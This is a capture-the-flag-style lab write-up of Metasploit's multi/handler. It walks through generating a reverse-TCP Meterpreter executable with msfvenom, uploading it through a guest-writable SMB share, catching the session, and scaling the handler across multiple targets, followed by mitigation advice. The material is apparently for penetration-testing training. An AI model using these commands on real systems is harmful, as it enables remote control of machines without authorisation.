# Metasploit's exploit/multi/handler — Payload Generation, Delivery & Catching Sessions

**Category:** Exploitation / Post-Exploitation — Metasploit Framework
**Platform:** TryHackMe
**Target:** Stratford Systems Windows Server (Windows Server 2019)

## Overview

`exploit/multi/handler` is Metasploit's universal listener — it isn't tied to any single exploit, but instead catches callbacks from **any** payload type generated with `msfvenom` (Meterpreter, command shells, PHP/Python reverse shells, and more). This write-up covers the complete generate → deliver → catch workflow end-to-end, the single most common reason handlers silently fail, and several operational tips for running handlers reliably against multiple targets.

## 1. Generating the Payload

```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.128.79.29 LPORT=4444 -f exe -o shell.exe
```
- `-p` — the payload type (here, a **stageless** Windows x64 Meterpreter reverse-TCP payload — note the underscore `_reverse_tcp`, not a slash)
- `LHOST` / `LPORT` — the attacker's callback address and port, baked directly into the generated binary
- `-f exe` — output format (a Windows executable)
- `-o shell.exe` — output filename

## 2. Setting Up the Handler

```
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set PAYLOAD windows/x64/meterpreter_reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.128.79.29
msf6 exploit(multi/handler) > set LPORT 4444
msf6 exploit(multi/handler) > run
[*] Started reverse TCP handler on 10.128.79.29:4444
```

The handler is now listening. Once the generated payload executes on the target and connects back, the session is established automatically:
```
[*] Meterpreter session 1 opened (10.128.79.29:4444 -> MACHINE_IP:55320) at 2026-03-18 17:15:42 +0000
meterpreter >
```

## The Golden Rule: Everything Must Match

The single most common reason a handler fails to catch a shell is a **mismatch** between the `msfvenom`-generated payload and the handler's configuration:

| Parameter | In `msfvenom` | In `multi/handler` | Must Match? |
|---|---|---|---|
| Payload | `-p windows/x64/meterpreter_reverse_tcp` | `set PAYLOAD windows/x64/meterpreter_reverse_tcp` | Exactly |
| LHOST | `LHOST=10.128.79.29` | `set LHOST 10.128.79.29` | Exactly |
| LPORT | `LPORT=4444` | `set LPORT 4444` | Exactly |

**Critical failure mode:** this mismatch produces **no error message whatsoever**. The target connects, the handler simply doesn't recognize the connection's payload type, and nothing happens — making this the first thing to double-check whenever a shell "should have" connected but didn't.

**A particularly easy mistake:** generating a **staged** payload (`windows/x64/meterpreter/reverse_tcp` — note the **slash**) but configuring the handler for a **stageless** payload (`windows/x64/meterpreter_reverse_tcp` — note the **underscore**), or vice versa. These are entirely different payload types despite the nearly identical name, and the handler must match exactly.

## 3. Full Generate → Deliver → Catch Workflow

**Step 1 — Generate the payload** (as above).

**Step 2 — Start the handler**, ideally in a separate terminal or as a backgrounded job (see below) so it's actively listening *before* delivery.

**Step 3 — Deliver the payload** — in this case, via an SMB upload using a built-in Metasploit auxiliary module rather than manual file transfer:
```
msf6 > use auxiliary/admin/smb/upload_file
msf6 auxiliary(admin/smb/upload_file) > set rhosts MACHINE_IP
msf6 auxiliary(admin/smb/upload_file) > set smbuser guest
msf6 auxiliary(admin/smb/upload_file) > set smbshare public
msf6 auxiliary(admin/smb/upload_file) > set lpath /root/shell.exe
msf6 auxiliary(admin/smb/upload_file) > set rpath shell.exe
msf6 auxiliary(admin/smb/upload_file) > exploit

[+] MACHINE_IP:445 - /root/shell.exe uploaded to shell.exe
```
This demonstrates that an **anonymous/guest-writable SMB share** is enough to deliver a payload directly onto the target, with no exploit of a specific vulnerability required for the delivery step itself.

**Step 4 — Execute the payload on the target:**
```
C:\public>shell.exe
```

**Step 5 — Catch the session:**
```
[*] Meterpreter session 1 opened (10.128.79.29:4444 -> MACHINE_IP:55320) at 2026-03-18 17:20:15 +0000
meterpreter > sysinfo
Computer        : CAPSTONE
OS              : Windows Server 2019 (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 0
Meterpreter     : x64/windows
```
`sysinfo` confirms a fully interactive Meterpreter session on the target, ready for post-exploitation.

## Handler Operational Tips

### Running the Handler in the Background
```
msf6 exploit(multi/handler) > run -j
[*] Exploit running as background job 0.
[*] Started reverse TCP handler on 10.128.79.29:4444
```
`-j` backgrounds the handler as a job, freeing `msfconsole` for other work while it continues listening. New sessions appear as notifications and can be attached with `sessions -i <id>`.

### `ExitOnSession` — Catching Multiple Targets with One Handler
By default, the handler **stops listening** once the first session is established. When the same payload has been distributed to multiple hosts and every resulting connection needs to be caught by a single handler:
```
msf6 exploit(multi/handler) > set ExitOnSession false
```

### `AutoRunScript` — Automating Post-Exploitation Setup
Runs a specified command/script automatically whenever a new session opens — e.g. automatically migrating Meterpreter to a more stable host process:
```
msf6 exploit(multi/handler) > set AutoRunScript post/windows/manage/migrate
```
Saves manual repetitive steps when expecting multiple incoming sessions that all need the same initial post-exploitation treatment.

## Key Takeaways

- **The handler and the generated payload are two independently configured things that must agree exactly** — payload type, LHOST, and LPORT all have to match precisely, and a mismatch fails **silently** with no error, making this the first troubleshooting step whenever a shell doesn't connect.
- **Staged vs. stageless payload naming (`/` vs. `_`) is a subtle but critical distinction** — they are different payloads entirely despite looking almost identical in the module name.
- **Delivery doesn't require a vulnerability exploit on its own** — an anonymous/guest-writable SMB share was sufficient here to place the payload directly on the target, reinforcing that misconfigurations (not just CVEs) are often the easiest path to code execution.
- **`run -j`, `ExitOnSession false`, and `AutoRunScript` turn a one-shot handler into a scalable listening/automation setup** — essential when operating against more than a single target, or when consistent post-exploitation steps (like process migration) are needed on every session.

## Mitigation

- Disable anonymous/guest access to SMB shares; require authenticated, least-privilege access to any file share.
- Monitor for and alert on executable files written to shares, and restrict write access to shares that don't require it.
- Deploy endpoint detection (EDR) capable of flagging reverse-shell/Meterpreter network behavior (outbound connections to unusual ports, in-memory payload execution patterns) rather than relying on signature-based AV alone.
- Egress-filter outbound connections from servers to unexpected high ports, reducing the viability of arbitrary reverse-TCP callbacks succeeding even if a payload executes.
- Patch and harden systems to prevent the initial payload-delivery vector (e.g. disabling guest SMB access) rather than relying solely on catching the resulting connection.

## Tools Used

- **Metasploit Framework** (`msfconsole`, `msfvenom`, `exploit/multi/handler`, `auxiliary/admin/smb/upload_file`) — payload generation, delivery, and session handling

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
